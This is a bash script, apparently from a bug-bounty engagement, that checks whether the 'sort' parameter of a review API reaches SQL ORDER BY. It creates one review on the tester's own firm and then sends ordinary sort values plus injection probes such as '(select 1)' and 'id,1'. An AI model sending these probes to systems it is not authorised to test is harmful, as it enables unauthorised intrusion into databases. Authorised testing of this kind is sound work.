#!/usr/bin/env bash
# sqli_orderby.sh — доказательный тест ORDER BY в review/index.
#
# Проблема прошлого прогона: на фирме был ОДИН отзыв -> порядок не наблюдаем,
# а sort=nosuchfield не падал. Возможно, sort вообще игнорируется; возможно,
# просто нечего было сортировать.
#
# Теперь: создаём второй отзыв на СВОЕЙ фирме 96978 и смотрим ФАКТИЧЕСКИЙ порядок id
# при разных sort. Если порядок меняется -> sort уходит в SQL, и B-варианты надо
# проверять заново. Если не меняется ни на чём -> параметр мёртвый.
#
# Только свои объекты, только чтение + 1 создание отзыва на своей фирме.
#
# Usage: bash _tools/sqli_orderby.sh   (читать ./.ai-out/sqli_orderby.log)
set -u
cd "$(dirname "$0")/.." || exit 1
set -a; . ./.env; set +a

H_BB="X-Bug-Bounty: Al_x_Pv"
API="https://myreviews.dev/v1"
T1="$MR_ACC1_JWT"
F1=96978
PAUSE=1.0

echo "=== ORDER BY TEST $(date -Is) ==="

echo
echo "--- создаём ВТОРОЙ отзыв на своей фирме $F1"
curl -s -m 40 -g -X POST -H "Authorization: Bearer $T1" -H "$H_BB" \
  -F "Review[message]=Второй отзыв для проверки сортировки. $(date '+%F %T')" \
  -F "Review[rating]=3" -F "Review[username]=ACC1 Second" \
  "$API/review/create?firm_id=$F1" -o /tmp/ob.json -w 'http=%{http_code}\n'
cat /tmp/ob.json; echo
sleep $PAUSE

ids() { # ids <label> <sort-value>
  local label="$1" sortv="$2"
  printf -- '%-34s ' "$label"
  curl -s -m 30 -g -H "Authorization: Bearer $T1" -H "$H_BB" \
    "$API/review/index?page=1&per-page=10&ReviewSearch%5Bfirm_id%5D=$F1&sort=$sortv" \
  | python3 -c "
import sys,json
try:
    d=json.load(sys.stdin)
    print('ids=', [r['id'] for r in d] if isinstance(d,list) else d)
except Exception as e:
    print('parse err / non-json')
"
  sleep $PAUSE
}

echo
echo "### Порядок id при разных sort"
ids "sort=+id"          "%2Bid"
ids "sort=-id"          "-id"
ids "sort=+date_create" "%2Bdate_create"
ids "sort=-date_create" "-date_create"
ids "sort=+rating"      "%2Brating"
ids "sort=-rating"      "-rating"

echo
echo "### Инъекционные значения (меняется ли порядок/ошибка)"
ids "sort=id,1"         "id%2C1"
ids "sort=1"            "1"
ids "sort=(select 1)"   "%28select%201%29"
ids "sort=nosuchfield"  "nosuchfield"

echo
echo "=== END ==="
echo "Если +id и -id дают РАЗНЫЙ порядок -> sort работает, тогда смотреть B-варианты."
echo "Если порядок везде одинаковый -> sort не применяется, SQLi через sort невозможен."
